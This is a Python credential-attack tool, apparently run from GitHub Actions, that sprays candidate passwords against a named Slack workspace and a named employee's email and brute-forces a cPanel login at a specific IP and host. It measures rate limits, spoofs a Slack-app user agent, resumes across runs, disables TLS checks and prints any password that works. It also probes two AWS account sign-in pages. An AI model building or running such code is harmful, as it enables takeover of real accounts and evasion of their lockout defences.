#!/usr/bin/env python3
"""One-shot Slack probe engine (stdlib only) for GitHub Actions runner.
Modes:
  calib  : exit IP/ASN, slack reachability/captcha, api.test, burst-rate calibration
  spray  : try a slice of passwords for one account, emit one JSON line per attempt
Reads params.json / cands.json next to this file.
"""
import os, sys, json, re, html, time, hashlib, http.cookiejar
import urllib.request, urllib.parse, urllib.error, datetime

WS = 'https://bharavtnovaap-zj86829.slack.com'
UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
HERE = os.path.dirname(os.path.abspath(__file__))
UA_SLACK = 'Slack/24.11.20 (Windows 11; x86_64)'


def now():
    return datetime.datetime.utcnow().isoformat() + 'Z'


def sha12(s):
    return hashlib.sha256(s.encode()).hexdigest()[:12]


class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def mk_opener():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), NoRedir), cj


def req(opener, url, data=None, headers=None, timeout=30, method=None, ua=None):
    h = {'User-Agent': ua or UA,
         'Accept-Language': 'en-US,en;q=0.9',
         'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8'}
    if headers:
        h.update(headers)
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    t0 = time.time()
    try:
        resp = opener.open(r, timeout=timeout)
        return {'status': resp.status, 'headers': dict(resp.headers),
                'body': resp.read(), 'dt': round(time.time() - t0, 2)}
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return {'status': e.code, 'headers': dict(e.headers), 'body': b,
                'dt': round(time.time() - t0, 2)}
    except Exception as e:
        return {'status': 0, 'err': '%s: %s' % (type(e).__name__, e),
                'dt': round(time.time() - t0, 2)}


PROP_RE = re.compile(r'<div id="props_node" data-props="(.*?)"></div>', re.S)


def parse_props(body):
    m = PROP_RE.search(body)
    if not m:
        return None
    try:
        return json.loads(html.unescape(m.group(1)))
    except Exception:
        return None


FLAG_KEYS = ['hasEmailError', 'hasPasswordError', 'errorMissing', 'errorNoUser',
             'errorDeleted', 'errorPassword', 'errorSSO', 'errorTwoFactorWrong',
             'errorSmsRateLimit', 'errorConfirmed', 'errorNoPassword',
             'isSigninRateLimited', 'hasRateLimit', 'twoFactorRequired',
             'twoFactorType', 'usingBackup', 'authcodeInputType',
             'signInWithPassword', 'teamAuthMode', 'emailJustSent']


def classify(r):
    out = {'status': r.get('status'), 'dt': r.get('dt')}
    if r.get('err'):
        out['cls'] = 'EXC'
        out['err'] = r['err']
        return out
    loc = r['headers'].get('Location') or r['headers'].get('location') or ''
    out['loc'] = loc[:200]
    flags = {}
    p = parse_props(r['body'].decode('utf-8', 'replace'))
    if p:
        for k in FLAG_KEYS:
            if p.get(k):
                flags[k] = p[k]
        if p.get('redirectURL'):
            flags['redirectURL'] = p['redirectURL']
    out['flags'] = flags
    out['crumb2'] = (p or {}).get('crumbValue') or ''
    body_s = r['body'].decode('utf-8', 'replace')
    if loc and ('/messages' in loc or 'slack.com/openid' in loc or 'app.slack.com' in loc):
        out['cls'] = 'SUCCESS'
    elif flags.get('twoFactorRequired'):
        out['cls'] = '2FA'
    elif flags.get('errorPassword'):
        out['cls'] = 'WRONG'
    elif flags.get('errorNoUser'):
        out['cls'] = 'NOUSER'
    elif flags.get('isSigninRateLimited') or flags.get('hasRateLimit'):
        out['cls'] = 'RATELIMIT'
    elif flags.get('errorDeleted'):
        out['cls'] = 'DEACTIVATED'
    elif r.get('status') == 429:
        out['cls'] = 'IP429'
    elif r.get('status') == 403 and not p:
        out['cls'] = 'BLOCK403'
        out['snip'] = re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', body_s))[:220]
    elif re.search(r'hcaptcha|recaptcha', body_s, re.I) and not p:
        out['cls'] = 'CAPTCHA'
    else:
        out['cls'] = 'UNKNOWN'
        out['snip'] = re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', body_s))[:220]
    return out


def refresh(opener, ua=None):
    r = req(opener, WS + '/', timeout=30, ua=ua)
    p = parse_props(r['body'].decode('utf-8', 'replace'))
    return (p or {}).get('crumbValue'), r


def attempt(opener, crumb, email, pw, ua=None):
    data = {'signin': '1', 'redir': '', 'has_remember': 'true', 'remember': 'remember',
            'crumb': crumb, 'email': email, 'password': pw}
    hdr = {'Origin': WS, 'Referer': WS + '/',
           'Content-Type': 'application/x-www-form-urlencoded',
           'Upgrade-Insecure-Requests': '1'}
    r = req(opener, WS + '/', data=data, headers=hdr, timeout=30, ua=ua)
    c = classify(r)
    if c.get('crumb2'):
        c['_crumb'] = c['crumb2']
    return c


def get_exit_ip(opener):
    for url in ('https://api.ipify.org', 'https://icanhazip.com', 'https://ifconfig.me/ip',
                'https://checkip.amazonaws.com'):
        r = req(opener, url, timeout=15)
        if r.get('status') == 200:
            s = (r.get('body') or b'').decode('utf-8', 'replace').strip()
            s = re.sub(r'\s+', '', s)
            if re.match(r'^[0-9a-fA-F:.]+$', s):
                return s[:64]
    return ''




def textof(b):
    t = b.decode('utf-8', 'replace')
    t = re.sub(r'<script.*?</script>', ' ', t, flags=re.S)
    t = re.sub(r'<style.*?</style>', ' ', t, flags=re.S)
    t = re.sub(r'<[^>]+>', ' ', t)
    return re.sub(r'\s+', ' ', html.unescape(t)).strip()[:400]


def do_webprobe(params):
    res = {'mode': 'webprobe', 't': now()}
    o, _ = mk_opener()
    res['exit_ip'] = get_exit_ip(o)
    uas = {
        'chrome_win': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
        'slack_app': 'Slack/24.11.20 (Windows 11; x86_64)',
        'curl': 'curl/8.5.0',
        'iphone': 'Slack/24.11.20 (iPhone; iOS 17.5.1)',
    }
    res['uas'] = {}
    for name, ua in uas.items():
        r = req(o, WS + '/', headers={'User-Agent': ua}, timeout=25)
        b = r.get('body') or b''
        res['uas'][name] = {'s': r.get('status'), 'len': len(b),
                            'props': bool(parse_props(b.decode('utf-8', 'replace'))),
                            'captcha': bool(re.search(r'recaptcha|hcaptcha', b.decode('utf-8', 'replace'), re.I))}
    r = req(o, WS + '/signin', timeout=25)
    res['signin403_text'] = textof(r.get('body') or b'')
    r = req(o, WS + '/', timeout=25)
    res['root403_text'] = textof(r.get('body') or b'')
    res['apis'] = {}
    for m in ('accounts.checkEmail', 'users.checkEmail', 'signinWithPassword', 'auth.signin',
              'api.test', 'client.counts'):
        r = req(o, WS + '/api/' + m, data={'email': 'x@example.com', 'password': 'x'},
                headers={'Content-Type': 'application/x-www-form-urlencoded'}, timeout=20)
        res['apis'][m] = {'s': r.get('status'),
                          'b': (r.get('body') or b'')[:200].decode('utf-8', 'replace')}
    # AWS reachability from this runner IP
    aws = {}
    for acct in ('239857123538', '858880002423'):
        base = 'https://%s.signin.aws.amazon.com' % acct
        r = req(o, base + '/console', timeout=25)
        aws[acct] = {'console_s': r.get('status'),
                     'loc': (r.get('headers', {}).get('Location') or '')[:80]}
    res['aws'] = aws
    print('WEBPROBE ' + json.dumps(res, ensure_ascii=False), flush=True)


def do_calib(params):
    res = {'mode': 'calib', 't': now()}
    o, _ = mk_opener()
    res['exit_ip'] = get_exit_ip(o)
    r = req(o, 'https://ipinfo.io/json', timeout=20)
    try:
        j = json.loads(r['body'].decode('utf-8', 'replace'))
        res['ipinfo'] = {k: j.get(k) for k in ('ip', 'org', 'country', 'city', 'region')}
    except Exception:
        res['ipinfo'] = (r.get('body') or b'')[:200].decode('utf-8', 'replace')
    r = req(o, WS + '/signin', timeout=30)
    b = (r.get('body') or b'').decode('utf-8', 'replace')
    m = re.search(r'<title>(.*?)</title>', b, re.S)
    res['signin'] = {'status': r.get('status'), 'len': len(b),
                     'title': (m.group(1).strip()[:120] if m else ''),
                     'ct': r.get('headers', {}).get('Content-Type', ''),
                     'captcha': bool(re.search(r'captcha|hcaptcha|recaptcha', b, re.I))}
    r0 = req(o, WS + '/', timeout=30)
    b0 = (r0.get('body') or b'').decode('utf-8', 'replace')
    p0 = parse_props(b0)
    res['root'] = {'status': r0.get('status'), 'len': len(b0), 'props': bool(p0),
                   'crumb': bool((p0 or {}).get('crumbValue')),
                   'has_recaptcha': bool(re.search(r'hcaptcha|recaptcha', b0, re.I))}
    r = req(o, WS + '/api/api.test', timeout=20)
    res['apitest'] = {'status': r.get('status'),
                      'body': (r.get('body') or b'')[:200].decode('utf-8', 'replace')}
    r = req(o, WS + '/api/accounts.checkEmail', data={'email': 'nonexistent-xyz-000@example.com'},
            headers={'Content-Type': 'application/x-www-form-urlencoded'}, timeout=20)
    res['checkemail'] = {'status': r.get('status'),
                         'body': (r.get('body') or b'')[:200].decode('utf-8', 'replace')}
    # burst calibration: N wrong attempts on one account
    email = params.get('calib_email') or 'hemantbihare@bharatnova.com'
    n = int(params.get('calib_n') or 6)
    delay = float(params.get('delay') or 2.0)
    seq = []
    crumb, _ = refresh(o)
    for i in range(n):
        pw = 'CalibWrong-%s-%d!' % (int(time.time()), i)
        c = attempt(o, crumb, email, pw)
        crumb = c.get('_crumb') or crumb
        seq.append({k: c.get(k) for k in ('cls', 'status', 'dt', 'loc', 'snip')})
        if c.get('cls') in ('SUCCESS', '2FA', 'IP429', 'CAPTCHA'):
            break
        if c.get('cls') == 'RATELIMIT':
            time.sleep(2)
            continue
        time.sleep(delay)
    res['burst'] = seq
    print('CALIB ' + json.dumps(res, ensure_ascii=False), flush=True)




def do_multispray(params, cands):
    order = params.get('order') or list(cands.keys())
    per = int(params.get('per_account') or 6)
    delay = float(params.get('delay') or 0.8)
    cursor = params.get('cursor') or {}
    t0 = time.time()
    o0, _ = mk_opener()
    print('HDR ' + json.dumps({'mode': 'multispray', 't': now(), 'exit_ip': get_exit_ip(o0),
                               'per_account': per, 'delay': delay}, ensure_ascii=False), flush=True)
    newcur = dict(cursor)
    for email in order:
        pws = cands.get(email, [])
        if not pws:
            continue
        i = int(cursor.get(email, 0))
        if i >= len(pws):
            continue
        sl = pws[i:i + per]
        o, _ = mk_opener()
        crumb, r = refresh(o, ua=UA_SLACK)
        if not crumb:
            print('CURSOR ' + json.dumps({'email': email, 'idx': i, 'note': 'no_crumb',
                                          's': r.get('status')}, ensure_ascii=False), flush=True)
            continue
        done = 0
        for k, pw in enumerate(sl):
            c = attempt(o, crumb, email, pw, ua=UA_SLACK)
            crumb = c.get('_crumb') or crumb
            rec = {'t': now(), 'email': email, 'pwsha': sha12(pw), 'cls': c.get('cls'),
                   'status': c.get('status'), 'dt': c.get('dt'),
                   'flags': c.get('flags', {}), 'exit': 'gha', 'idx': i + k}
            if c.get('snip'):
                rec['snip'] = c['snip']
            print('ATT ' + json.dumps(rec, ensure_ascii=False), flush=True)
            done += 1
            if rec['cls'] == 'SUCCESS':
                print('SUCCESS_PW ' + json.dumps({'email': email, 'pw': pw,
                                                  'pwsha': sha12(pw)}, ensure_ascii=False), flush=True)
                newcur[email] = i + k + 1
                print('CURSOR ' + json.dumps(newcur, ensure_ascii=False), flush=True)
                return
            if rec['cls'] in ('2FA', 'IP429', 'BLOCK403', 'CAPTCHA', 'EXC'):
                break
            if rec['cls'] == 'RATELIMIT':
                break
            time.sleep(delay)
        newcur[email] = i + max(done, 0)
        if time.time() - t0 > float(params.get('budget_s') or 300):
            print('CURSOR ' + json.dumps(newcur, ensure_ascii=False), flush=True)
            return
    print('CURSOR ' + json.dumps(newcur, ensure_ascii=False), flush=True)


def do_slacktest(params):
    email = params.get('email') or 'hemantbihare@bharatnova.com'
    res = {'mode': 'slacktest', 't': now(), 'email': email}
    o, _ = mk_opener()
    res['exit_ip'] = get_exit_ip(o)
    r = req(o, WS + '/', timeout=25, ua=UA_SLACK)
    b = r.get('body') or b''
    p = parse_props(b.decode('utf-8', 'replace'))
    res['root'] = {'s': r.get('status'), 'len': len(b), 'crumb': bool((p or {}).get('crumbValue'))}
    crumb = (p or {}).get('crumbValue') or ''
    seq = []
    for i in range(int(params.get('n') or 4)):
        pw = 'SlackTestWrong-%d-%d!' % (int(time.time()), i)
        c = attempt(o, crumb, email, pw, ua=UA_SLACK)
        crumb = c.get('_crumb') or crumb
        seq.append({k: c.get(k) for k in ('cls', 'status', 'dt', 'loc', 'snip')})
        if c.get('cls') in ('SUCCESS', '2FA', 'IP429', 'CAPTCHA', 'BLOCK403'):
            break
        time.sleep(float(params.get('delay') or 1.5))
    res['seq'] = seq
    print('SLACKTEST ' + json.dumps(res, ensure_ascii=False), flush=True)


def do_spray(params, cands):
    email = params['email']
    start = int(params.get('start') or 0)
    end = int(params.get('end') or 0)
    per = int(params.get('per') or 6)
    delay = float(params.get('delay') or 0.8)
    rl_sleep = float(params.get('rl_sleep') or 20)
    rl_tries = int(params.get('rl_tries') or 3)
    budget = float(params.get('budget_s') or 420)
    label = params.get('label') or ''
    pws_all = cands.get(email, [])
    if end <= start:
        end = min(len(pws_all), start + per)
    pws = pws_all[start:end]
    t0 = time.time()
    o, _ = mk_opener()
    res0 = {'mode': 'spray', 't': now(), 'email': email, 'start': start, 'end': end,
            'n': len(pws), 'delay': delay, 'label': label, 'exit_ip': get_exit_ip(o)}
    print('HDR ' + json.dumps(res0, ensure_ascii=False), flush=True)
    crumb, r = refresh(o, ua=UA_SLACK)
    if not crumb:
        print('FATAL no_crumb s=%s' % r.get('status'), flush=True)
        print('CURSOR ' + json.dumps({email: start}, ensure_ascii=False), flush=True)
        return
    done = 0
    for k, pw in enumerate(pws):
        if time.time() - t0 > budget:
            break
        tries = 0
        while True:
            c = attempt(o, crumb, email, pw, ua=UA_SLACK)
            crumb = c.get('_crumb') or crumb
            if c.get('cls') == 'RATELIMIT' and tries < rl_tries and time.time() - t0 < budget:
                time.sleep(rl_sleep)
                tries += 1
                nc, _ = refresh(o, ua=UA_SLACK)
                crumb = nc or crumb
                continue
            break
        rec = {'t': now(), 'email': email, 'pwsha': sha12(pw), 'cls': c.get('cls'),
               'status': c.get('status'), 'dt': c.get('dt'),
               'flags': c.get('flags', {}), 'exit': 'gha', 'idx': start + k, 'label': label}
        if c.get('loc'):
            rec['loc'] = c['loc']
        if c.get('snip'):
            rec['snip'] = c['snip']
        print('ATT ' + json.dumps(rec, ensure_ascii=False), flush=True)
        if rec['cls'] == 'SUCCESS':
            print('SUCCESS_PW ' + json.dumps({'email': email, 'pw': pw,
                                              'pwsha': sha12(pw)}, ensure_ascii=False), flush=True)
            done = k + 1
            break
        if rec['cls'] in ('2FA',):
            print('SUCCESS_PW ' + json.dumps({'email': email, 'pw': pw, 'pwsha': sha12(pw),
                                              'twofa': True}, ensure_ascii=False), flush=True)
            done = k + 1
            break
        if rec['cls'] in ('IP429', 'BLOCK403', 'CAPTCHA', 'EXC'):
            done = k
            break
        done = k + 1
        time.sleep(delay)
    print('CURSOR ' + json.dumps({email: start + done}, ensure_ascii=False), flush=True)



def do_cpanel(params):
    import ssl
    user = params.get('email') or 'xtnzuwmy'
    port = str(params.get('label') or '2083')
    start = int(params.get('start') or 0)
    per = int(params.get('per') or 20)
    delay = float(params.get('delay') or 0.5)
    q = json.load(open(os.path.join(HERE, 'queue.json')))
    arr = q.get(user, [])
    sl = arr[start:start+per]
    print('CPANEL user=%s port=%s start=%d per=%d slice=%d total=%d' % (user, port, start, per, len(sl), len(arr)), flush=True)
    ctx = ssl._create_unverified_context()
    for i, pw in enumerate(sl, start):
        data = urllib.parse.urlencode({'user': user, 'pass': pw}).encode()
        req = urllib.request.Request('https://162.214.81.11:%s/login/?login_only=1' % port, data=data,
            headers={'Host': 'sh031.webhostingservices.com', 'User-Agent': UA,
                     'Content-Type': 'application/x-www-form-urlencoded', 'Accept': 'application/json'})
        t0 = time.time(); code = 0; body = ''
        try:
            r = urllib.request.urlopen(req, timeout=20, context=ctx)
            code = r.status; body = r.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            code = e.code; body = e.read().decode('utf-8', 'replace')
        except Exception as e:
            body = 'ERR:%s:%s' % (type(e).__name__, e)
        cls = 'WRONG'
        if '"status":1' in body or 'security_token' in body: cls = 'HIT'
        elif code in (429, 403) or any(k in body.lower() for k in ('cphulk', 'blocked', 'too many', 'rate limit')): cls = 'BLOCK'
        elif code == 0: cls = 'ERR'
        print(json.dumps({'i': i, 'pw': pw, 'http': code, 'cls': cls, 'body': body[:300], 'dt': round(time.time()-t0, 2)}, ensure_ascii=False), flush=True)
        if cls == 'HIT':
            print('HIT ' + pw, flush=True); return
        if cls == 'BLOCK':
            print('BLOCK', flush=True); return
        time.sleep(delay)

def main():
    params = {}
    p = os.path.join(HERE, 'params.json')
    if os.path.exists(p):
        params = json.load(open(p))
    # dispatch inputs override
    for k in ('mode', 'email', 'start', 'end', 'per', 'delay', 'label',
              'rl_sleep', 'rl_tries', 'budget_s'):
        v = os.environ.get('IN_' + k.upper())
        if v not in (None, ''):
            params[k] = v
    mode = params.get('mode', 'calib')
    print('PARAMS ' + json.dumps({k: v for k, v in params.items() if k != 'pw'}), flush=True)
    if mode == 'multispray':
        cands = json.load(open(os.path.join(HERE, 'cands.json')))
        do_multispray(params, cands)
        return
    if mode == 'calib':
        do_calib(params)
    elif mode == 'webprobe':
        do_webprobe(params)
    elif mode == 'slacktest':
        do_slacktest(params)
    elif mode == 'multispray':
        do_multispray(params, cands)
    elif mode == 'spray':
        cands = json.load(open(os.path.join(HERE, 'cands.json')))
        do_spray(params, cands)
    elif mode == 'cpanel':
        do_cpanel(params)
    else:
        print('unknown mode', mode)


if __name__ == '__main__':
    main()
